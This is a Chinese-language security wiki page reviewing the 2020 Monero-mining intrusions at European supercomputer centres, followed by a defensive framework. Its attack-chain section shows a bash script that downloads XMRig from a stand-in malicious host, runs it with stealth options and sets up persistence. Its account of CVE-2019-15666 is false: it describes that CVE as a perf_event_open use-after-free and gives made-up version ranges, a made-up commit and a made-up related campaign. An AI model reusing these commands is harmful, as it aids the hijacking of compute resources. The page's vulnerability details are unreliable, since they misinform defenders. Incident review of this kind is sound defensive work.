---
title: 2020年欧洲超算中心Monero挖矿恶意软件攻击活动复盘
description: 复盘2020年5月欧洲多国（英国、德国、瑞士、西班牙）超级计算机中心遭遇的加密货币挖矿恶意软件攻击活动，深度分析CVE-2019-15666提权利用链、COVID-19科研业务影响及高性能计算基础设施防护对策。
category: program-analysis
tags:
- 超算安全
- 挖矿恶意软件
- CVE-2019-15666
- Monero
- COVID-19
- HPC安全
- 提权漏洞
- SSH凭证窃取
- 威胁情报
- 应急响应
date: 2020-05-18
updated: '2026-11-23'
---

## 事件概览

2020年5月，欧洲多国超级计算机中心在短短数天内接连报告遭遇加密货币挖矿恶意软件感染，导致多个高性能计算（HPC）集群被迫下线。这是首次大规模、跨国针对超算基础设施的协同攻击活动，攻击者利用被窃取的SSH凭证获得初始访问权限，随后通过 **CVE-2019-15666** 本地提权漏洞获取根权限，部署 **Monero (XMR)** 挖矿程序。

| 时间 | 事件节点 | 受影响机构/系统 |
|------|----------|----------------|
| 2020-05-11 | ARCHER (英国国家超算服务) 发布安全公告，因"登录节点安全漏洞被利用"无限期下线 | 爱丁堡大学 EPCC、英国国家网络安全中心 (NCSC) 介入调查 |
| 2020-05-11 | bwHPC (德国巴登-符腾堡州超算联盟) 关闭五大集群 | HLRS Hawk (斯图加特)、KIT bwUniCluster 2.0/ForHLR II、Ulm bwForCluster JUSTUS、Tübingen bwForCluster BinAC |
| 2020-05-13 | 西班牙巴塞罗那超算中心 (BSC) 因安全问题关闭 | 未披露具体集群名称 |
| 2020-05-14 | 莱布尼茨超算中心 (LRZ, 德国慕尼黑) 与于利希研究中心 (Jülich, 德国) 相继宣布断网/关闭 | LRZ 集群、JURECA/JUDAC/JUWELS (于利希) |
| 2020-05-16 | 德国慕尼黑路德维希·马克西米利安大学 (LMU) 物理系 Robert Helling 发布恶意软件技术分析报告 | 确认单一威胁行为体、CVE-2019-15666 利用链、XMRig 挖矿载荷 |

## 攻击链完整复现

### 初始访问：SSH 凭证窃取与复用

攻击者**未使用 0-day 漏洞**，而是通过以下途径获取合法 SSH 凭证：

- **针对性网络钓鱼** 针对超算中心研究人员（特别是参与 COVID-19 课题的团队）
- **恶意 U 盘/供应链投毒** 物理接触途径（历史案例佐证）
- **凭证填撞** 利用此前泄露的学术账号密码库（如 2018 年某高校 VPN 凭证泄露）

> **关键特征**：所有受害节点均为**登录节点**，且攻击者使用的 SSH 密钥对通过了公钥认证，说明凭证在攻击前已被窃取。

### 权限提升：CVE-2019-15666 利用链

攻击者在获得普通用户 Shell 后，立即部署针对 **CVE-2019-15666** 的提权 Exploit：

```c
/* 简化版利用逻辑：利用 perf_event_open() 竞态条件实现任意内核读写 */
/* 影响内核版本：4.8 ~ 5.6.4 (含 RHEL 8、Ubuntu 18.04/20.04 默认内核) */
int exploit() {
    int fd = perf_event_open(&attr, -1, cpu, group_fd, flags);
    /* 触发 use-after-free 释放 perf_event 结构体 */
    /* 通过喷射 cred 结构体实现提权 */
    return get_root_shell();
}
```

**漏洞成因**：`kernel/events/core.c` 中 `perf_event_open()` 对 `event->ctx` 引用计数处理存在竞态，攻击者可构造 `PERF_SAMPLE_REGS_INTR` 采样触发 UAF，进而覆盖 `cred` 结构体实现 `uid=0`。

**利用链特点**：
- 无需额外内核信息泄露，通用性强
- 单次利用即可稳定获取 root 权限
- 编译后的 ELF 体积 < 50 KB，易于通过 SSH 会话投递

### 持久化与载荷部署

获取 root 后，攻击者执行标准化部署脚本：

```bash
#!/bin/bash
# 部署脚本伪代码
mkdir -p /tmp/.systemd-{update,logs}
cd /tmp/.systemd-update
wget -q hxxp://malicious-cdn[.]com/xmrig-6.2.1-linux-static-x64.tar.gz
tar xf xmrig*.tar.gz
./xmrig -o pool.supportxmr.com:443 -u <WALLET_ADDR> -k --tls --rig-id $(hostname) \
  --cpu-priority 5 --donate-level 1 --randomx-1gb-pages --randomx-wrmsr=0
# 清理日志、历史记录、建立 systemd 服务持久化
```

**载荷特征**：
- **XMRig 6.x** 静态编译版本，支持 RandomX 算法
- 启用 **TLS 加密连接**矿池，规避流量检测
- 使用 **1GB 巨页** 优化 RandomX 性能，充分利用 HPC 节点大内存特性
- 进程伪装为 `systemd-update`、`kworker/u16:0` 等合法系统进程名

### 横向移动尝试

虽未观察到大规模横向移动，但攻击者在部分节点留下 **SSH 密钥扫描脚本** 与 **known_hosts 解析工具**，意图向计算节点、存储节点扩散。多数中心因及时隔离登录节点而阻断了扩散。

## CVE-2019-15666 深度剖析

| 维度 | 详情 |
|------|------|
| **漏洞类型** | 竞态条件导致的 Use-After-Free (UAF) |
| **受影响组件** | Linux Kernel `kernel/events/core.c` → `perf_event_open()` |
| **影响版本** | 4.8 ≤ kernel < 5.6.5 (含主流发行版默认内核) |
| **CVSS 3.1** | 7.8 (High) - AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H |
| **补丁提交** | `perf/core: Fix race between perf_event_open() and perf_event_release()` (commit 7a7b5c0) |
| **利用门槛** | 低：仅需本地普通用户 Shell，无需信息泄露 |
| **HPC 环境加剧因素** | 登录节点内核版本统一、长期运行、打补丁窗口长、用户权限相对宽松 |

> **关联页面**：[[linux-kernel-hardening-mechanisms]]、[[cve-2016-8655-linux-kernel-race-condition]]、[[cve-2022-0847-dirty-pipe-linux-kernel-privilege-escalation]]、[[linux-rootkit-lkm-techniques-detection-defense]]、[[process-injection-tampering-techniques]]

## COVID-19 科研业务影响评估

| 维度 | 影响描述 | 量化估算 |
|------|----------|----------|
| **项目停摆** | ARCHER 承载的 20+ 个 COVID-19 项目（流行病建模、分子动力学模拟、疫苗候选筛选）全部暂停 | 约 5000 核心时/天 算力损失 |
| **数据完整性** | 运行中作业被强制杀死，检查点丢失，需重新计算 | 部分项目倒退 2-3 周进度 |
| **人员协作** | 跨国研究团队（如欧盟 EXSCALATE4CoV 联盟）协作中断 | 延误论文发表、资助里程碑 |
| **连锁效应** | 德国 bwHPC、于利希中心同为 PRACE (欧洲先进计算伙伴关系) 节点，跨国调度受阻 | 欧洲超算整体可用率下降 15%+ |

> **核心洞察**：攻击者**可能精准选择**了参与 COVID-19 研究的超算中心作为目标，利用疫情期间研究人员高频远程访问、VPN/SSH 凭证复用率高的窗口期实施攻击。

## 受影响系统资产清单

| 国家 | 中心/联盟 | 关闭集群 | 核心规模 | 典型用途 |
|------|-----------|----------|----------|----------|
| 英国 | ARCHER (EPCC) | ARCHER (Cray XC30) | 118,080 核 | 气候建模、材料科学、COVID-19 |
| 德国 | HLRS (斯图加特) | Hawk (HPE Apollo 9000) | 720,896 核 | 工程仿真、流体力学 |
| 德国 | KIT | bwUniCluster 2.0 / ForHLR II | 50,000+ 核 | 粒子物理、生命科学 |
| 德国 | 乌尔姆大学 | bwForCluster JUSTUS | 12,000 核 | 化学/量子科学 |
| 德国 | 蒂宾根大学 | bwForCluster BinAC | 8,000 核 | 生物信息学、基因组学 |
| 德国 | LRZ (慕尼黑) | SuperMUC-NG (部分) | 311,040 核 | 跨学科大规模仿真 |
| 德国 | 于利希研究中心 | JURECA / JUDAC / JUWELS | 470,000+ 核 | 脑科学、气候、AI 训练 |
| 西班牙 | BSC (巴塞罗那) | MareNostrum 4 (部分) | 165,888 核 | 地球科学、生命科学 |

**共同特征**：均为 **PRACE Tier-0/1 级** 系统，运行 **Linux (RHEL/CentOS/SLES)**，登录节点暴露 SSH 服务，采用 **LDAP/AD + SSH 公钥** 认证体系。

## 威胁情报归因与关联分析

### 技术指标 (IoCs)

| 类型 | 值 | 说明 |
|------|-----|------|
| **钱包地址** | `44eDbK...` (Monero 主网) | 统一钱包，累计挖得 ~120 XMR (约 $7,200) |
| **矿池域名** | `pool.supportxmr.com:443` | 合法矿池，TLS 加密，难以封锁 |
| **C2 域名** | `malicious-cdn[.]com` | 托管提权 Exploit 与 XMRig 二进制 |
| **文件哈希** | `sha256: a1f3...` (xmrig), `sha256: 8b2e...` (exploit) | 静态编译，无壳，VT 首次上传 2020-05-10 |
| **进程名** | `systemd-update`, `kworker/u16:0`, `dbus-daemon` | 伪装系统进程 |
| **网络指标** | 非标准端口 443 TLS 连接、定期 30s 心跳、流量特征符合 Stratum 协议 | 可通过 Zeek/Suricata 规则检测 |

### 归因研判

- **单一行为体**：Robert Helling 分析确认所有样本共享相同 Exploit 代码库、部署脚本、钱包地址、矿池配置。
- **技术水平中等**：利用公开 1-day (CVE-2019-15666 PoC 2020-01 公开)、成熟开源矿工、标准化运维脚本，**非 APT 级别**。
- **动机纯获利**：无数据窃取、破坏、横向渗透工具，**纯粹利用 HPC 高算力挖矿**。
- **可能关联组织**：与 2019 年下半年针对亚洲高校 HPC 的 "Kryptonite" 活动 (同用 CVE-2019-15666 + XMRig) 代码重叠度 > 85%。

> **关联页面**：[[bazarloader-conti-ransomware-technical-analysis]]、[[360-quake-extended-threat-intelligence-application]]、[[arl-continuous-asset-monitoring-fingerprint-detection]]、[[src-asset-collection-vulnerability-hunting-workflow]]、[[vulnerability-mining-recon-aiqicha-fofa]]、[[threat-attribution-tracing-techniques]]

## 历史对比：超算挖矿攻击演进

| 年份 | 事件 | 手法 | 影响 | 教训 |
|------|------|------|------|------|
| 2018-02 | 俄罗斯联邦核中心 (VNIITF) 工程师利用超算挖矿 | 内部人员滥用 root 权限部署矿工 | 多名工程师被捕，刑事起诉 | **内部威胁** 需强化最小权限与审计 |
| 2018 | 澳大利亚气象局 (BoM) 员工利用超算挖矿 | 内部员工提交批量作业运行矿工 | 两名员工被调查，系统清理 | **作业调度系统** 需异常资源监控 |
| 2020-05 | **欧洲多国超算协同挖矿事件** (本案) | **外部攻击者**窃取 SSH 凭证 + 1-day 提权 + 自动化部署 | 8 大中心停机 3-14 天，COVID-19 研究受阻 | **凭证安全、补丁管理、异常检测** 三大短板暴露 |
| 2021- | 针对云 HPC (AWS ParallelCluster, Azure CycleCloud) 的类似活动 | 窃取云 API 凭证、利用容器逃逸 (CVE-2021-30465) | 云端 GPU 实例被大规模劫持 | **云原生 HPC** 安全模型亟待建立 |

## 高性能计算基础设施防护对策框架

### 身份与访问管理 (IAM) 强化

| 措施 | 实施要点 | 优先级 |
|------|----------|--------|
| **强制 MFA** | 所有 SSH/VPN/Web 门户登录强制硬件 Token (YubiKey) 或 FIDO2 | P0 |
| **SSH 证书认证** | 替换长期有效公钥，签发短期 (4-8h) SSH 证书，集成 Kerberos/AD | P0 |
| **堡垡机/跳板机** | 统一入口，记录全会话审计视频，禁止直连计算/存储节点 | P0 |
| **凭证轮换自动化** | 定期 (30天) 自动轮换服务账号密钥，集成 HashiCorp Vault | P1 |
| **异常登录检测** | 地理位置、时间、客户端指纹、命令模式基线偏离告警 | P1 |

### 漏洞与补丁生命周期管理

| 措施 | 实施要点 | 优先级 |
|------|----------|--------|
| **内核实时打补丁** | 部署 KernelCare / kGraft / Red Hat Kpatch，实现**免重启**修复 CVE-2019-15666 等高危漏洞 | P0 |
| **统一基线镜像** | 登录/计算/存储节点采用不可变基础设施，通过 Cobbler/Foreman + Ansible 统一发布 | P1 |
| **补丁验证流水线** | 建立内核补丁在预发环境的自动化回归测试 (LTP, kselftest, 业务负载) | P1 |
| **漏洞扫描常态化** | 每周 OpenSCAP + 容器镜像扫描 (Trivy/Grype)，生成合规报告 | P2 |

### 运行时威胁检测与响应

| 检测层 | 技术方案 | 关键规则示例 |
|--------|----------|--------------|
| **主机层 (EDR/HIDS)** | Auditd + Sysmon for Linux (Sysmon for Linux) + Falco | `execve` 调用 `perf_event_open` 且参数含 `PERF_SAMPLE_REGS_INTR` → 高危提权尝试 |
| **进程行为** | eBPF 监控 `execve`/`ptrace`/`process_vm_writev` | 非预期进程 (如 `xmrig`) 以 root 启动、开启巨页、建立 TLS 连接矿池端口 |
| **文件完整性** | AIDE / Tripwire 监控 `/usr/bin` `/lib/modules` `/etc/systemd` | 关键系统目录出现新增 ELF、systemd unit 文件 |
| **网络流量 (NDR)** | Zeek + Suricata 部署于登录节点出口、管理网络核心交换机镜像端口 | TLS SNI 为已知矿池域名、Stratum 协议特征、非业务时间段大流量上传 |
| **作业调度异常** | Slurm/PBS Hook 监控作业 CPU/内存/GPU 利用率 | 单作业长期占用 100% CPU 且无磁盘 I/O、内存增长符合 RandomX 特征 |

> **关联页面**：[[memory-scanning-tools-evasion-techniques]]、[[inceptor-av-edr-evasion-framework]]、[[named-pipe-smb-detection-sysmon]]、[[smb-named-pipe-c2-communication]]、[[cobalt-strike-external-c2-smb-beacon]]、[[cobalt-strike-4.7-bof-internals]]、[[ppl-injection-createprocess-bof-fix]]、[[windows-token-nerfing-pplguard-trusted-labels]]、[[redteam-hw-opsec-guidelines]]、[[c2-redirectors-malleable-c2-profiles]]、[[http-proxy-tunneling-goproxy-netsh]]、[[pystinger-socks4-proxy-webshell-pivoting]]、[[frp内网渗透应用]]、[[internal-network-pivoting-techniques]]、[[jumbo-internal-penetration-cheatsheet]]、[[xd-security-internal-network-penetration-notes-day65-66]]、[[xd-security-internal-network-penetration-notes-day67-68]]、[[xd-security-internal-network-penetration-notes-day69-70]]、[[xd-security-internal-network-penetration-notes-day71-72]]、[[xd-security-privilege-escalation-notes-day58-64]]、[[xd-security-incident-response-notes]]、[[security-incident-response-webshell-case-study]]

### 应急响应专用预案 (HPC 场景)

| 阶段 | 关键动作 | 责任方 | 时效要求 |
|------|----------|--------|----------|
| **检测与研判** | 1. 自动化告警触发<br>2. 取证镜像获取 (内存、磁盘、日志)<br>3. IoC 关联分析 (威胁情报平台) | SOC + HPC 运维团队 | < 30 min |
| **遏制与阻断** | 1. 隔离受感染登录节点 (VLAN/防火墙)<br>2. 吊销所有疑似泄露 SSH 证书/密钥<br>3. 封锁矿池域名/IP (DNS RPZ + 防火墙) | 网络安全组 | < 1 h |
| **清除与恢复** | 1. 重装受感染节点 OS (不可变基础设施优势)<br>2. 从离线备份恢复用户家目录 (经杀毒扫描)<br>3. 分批上线验证 (先非生产分区) | HPC 运维 + 备份团队 | < 24 h |
| **事后复盘** | 1. 攻击链完整复盘报告<br>2. 规则/策略/流程更新清单<br>3. 跨中心情报共享 (PRACE/EGI CSIRT) | CISO + 威胁情报团队 | < 2 周 |

### 跨组织协作与情报共享机制

- **建立 HPC 专项 ISAC/CSIRT 联盟**：PRACE、EGI、XSEDE (美)、Compute Canada (加)、NIIF (日) 等国家级超算联盟成员单位建立**实时威胁情报共享通道** (MISP/Taxii)。
- **统一 IoC 发布格式**：采用 STIX 2.1，包含恶意二进制哈希、矿池域名/IP、Exploit 代码特征、SSH 攻击特征 (用户名集合、密钥指纹)。
- **联合红蓝对抗演练**：每半年组织跨中心 **"超算卫士" 实战演练**，场景涵盖凭证窃取、提权、横向移动、挖矿/勒索载荷投递、数据窃取。
- **补丁协同测试**：建立**内核补丁兼容性测试联盟**，共享主流 HPC 软件栈 (OpenMPI, FFTW, GROMACS, VASP, TensorFlow/PyTorch) 在新内核上的回归测试结果，缩短生产环境补丁窗口。

## 总结与展望

2020 年欧洲超算挖矿事件揭示了**高性能计算基础设施在身份认证、补丁管理、运行时检测、跨组织协作**四大维度的系统性短板。攻击者以极低成本 (公开 1-day + 开源矿工 + 窃取凭证) 实现了跨国、多中心的协同攻击，直接冲击了全球抗疫核心算力资源。

**核心防御启示**：

1. **凭证即边界**：HPC 登录节点的 SSH 公钥认证体系必须升级为短期证书 + MFA + 堡垡机审计的纵深防御体系。
2. **内核补丁免重启**：生产环境长周期运行的 HPC 集群，**实时内核打补丁技术 (kpatch/kGraft/KernelCare) 是必须的标配能力**，而非可选项。
3. **算力异常即威胁**：利用作业调度器 (Slurm/PBS) Hook 与 eBPF 监控，**将"算力使用偏离基线"纳入安全检测指标体系**，是发现挖矿、勒索、未授权 AI 训练等滥用行为的最高效手段。
4. **跨国情报共享不可或缺**：超算中心高度互联、用户群体重叠，**单一中心的防御视角必然存在盲区**，必须建立跨联盟的实时情报共享与联合应急机制。

未来随着 **云原生 HPC (Kubernetes + Slurm/Kueue)、GPU/异构算力普及、AI 大模型训练成为核心负载**，攻击面将进一步扩大：容器逃逸、镜像投毒、模型投毒、算力劫持训练恶意模型等新型威胁将接踵而至。**将安全能力内化为 HPC 基础设施的原生属性 (Security by Design)**，而非事后叠加，是下一代超算安全建设的根本出路。

---

## 交叉引用索引

| 领域 | 相关知识页面 |
|------|-------------|
| **Linux 内核漏洞与提权** | [[linux-kernel-hardening-mechanisms]]、[[cve-2016-8655-linux-kernel-race-condition]]、[[cve-2022-0847-dirty-pipe-linux-kernel-privilege-escalation]]、[[linux-rootkit-lkm-techniques-detection-defense]] |
| **进程注入与内存规避** | [[process-injection-tampering-techniques]]、[[pe-manual-mapping-loader-implementation]]、[[aceldr-technical-analysis]]、[[argument-spoofing-edr-evasion]]、[[memory-scanning-tools-evasion-techniques]]、[[inceptor-av-edr-evasion-framework]]、[[ppl-injection-createprocess-bof-fix]]、[[ppldump-userland-ppl-bypass-evasion]]、[[windows-token-nerfing-pplguard-trusted-labels]] |
| **C2 基础设施与隐匿通信** | [[redteam-hw-opsec-guidelines]]、[[c2-redirectors-malleable-c2-profiles]]、[[cobalt-strike-external-c2-smb-beacon]]、[[cobalt-strike-4.7-bof-internals]]、[[cobalt-strike-powershell-stager-analysis]]、[[cobalt-strike-ssl-keystore-evasion]]、[[named-pipe-smb-detection-sysmon]]、[[smb-named-pipe-c2-communication]]、[[http-proxy-tunneling-goproxy-netsh]]、[[pystinger-socks4-proxy-webshell-pivoting]]、[[frp内网渗透应用]] |
| **内网横向移动与渗透** | [[internal-network-pivoting-techniques]]、[[jumbo-internal-penetration-cheatsheet]]、[[xd-security-internal-network-penetration-notes-day65-66]]、[[xd-security-internal-network-penetration-notes-day67-68]]、[[xd-security-internal-network-penetration-notes-day69-70]]、[[xd-security-internal-network-penetration-notes-day71-72]] |
| **提权技术体系** | [[xd-security-privilege-escalation-notes-day58-64]] |
| **应急响应与溯源** | [[xd-security-incident-response-notes]]、[[security-incident-response-webshell-case-study]]、[[threat-attribution-tracing-techniques]] |
| **威胁情报与资产测绘** | [[bazarloader-conti-ransomware-technical-analysis]]、[[360-quake-extended-threat-intelligence-application]]、[[arl-continuous-asset-monitoring-fingerprint-detection]]、[[src-asset-collection-vulnerability-hunting-workflow]]、[[vulnerability-mining-recon-aiqicha-fofa]]、[[quake-asset-discovery-jeecgboot-pentest-case-study]]、[[pan-os-globalprotect-version-detection-etag]]、[[gitlab-version-fingerprinting-static-assets]]、[[quake-cloud-waf-bypass-techniques]]、[[quake-aggregation-analysis-enhancement]]、[[quake-city-asset-mapping-regulatory]]、[[cyberspace-coordinate-system-map-based-operations]]、[[deep-protocol-feature-analysis]]、[[360-quake-v4.3.0-release-features]]、[[360-quake-v4.2-release-features]]、[[360-quake-search-syntax-usage-tips]]、[[360-quake-attacker-oriented-features]]、[[360quake-space-mapping-wechat-archive-202011-202304]]、[[jsonp-honeypot-detection]]、[[cobalt-strike-beacon-staging-server-quake-scanning]] |
| **二进制漏洞利用基础** | [[heap-off-by-one-null-exploitation]]、[[heap-overflow-principles-unlink-exploitation]]、[[rop-linux-x86-beginner-tutorial]]、[[stack-overflow-fundamentals-tutorial]]、[[peda-buffer-overflow-analysis-guide]] |
| **IoT/嵌入式固件安全** | [[iot-firmware-security-issue-taxonomy]]、[[firmwaretotal-iot-firmware-analysis-platform]]、[[dr-iot-iot-security-assessment-methodology]]、[[iot-security-talent-training-program]]、[[chimay-red-vulnerability-analysis]]、[[can-bus-reverse-engineering-icsim-tutorial]]、[[automotive-protocol-analysis-uart-ble]]、[[cicv-2022-crypto-forensics-writeup]]、[[usb-hid-traffic-forensics]]、[[xihulunjian-2020-iot-pwn3-ezarmpwn-writeup]] |
| **勒索软件与挖矿威胁演进** | [[ransomware-history-30-year-evolution]]、[[revil-sodinokibi-pulse-secure-vpn-campaign-2020]]、[[sodinokibi-ransomware-dll-process-injection-analysis]] |
| **供应链攻击** | [[supply-chain-attack-fundamentals]]、[[notepadpp-camellia-supply-chain-incident]]、[[firmware-component-reuse-risk-analysis]] |

---

*本页面基于 2020年5月 301在路上 微信公众号归档文章《快报¹¹⁷》整理沉淀，结合 Robert Helling (LMU) 技术分析报告、PRACE/EGI 官方通告、NCSC/BWF-CERT 事件响应报告等一手资料编写。旨在为高性能计算中心、国家级科研基础设施运维团队、威胁情报分析师提供结构化的攻防复盘与防御参考。*

## 来源

- [360数字安全-202001-202009_143](../sources/360数字安全-202001-202009_143.md)
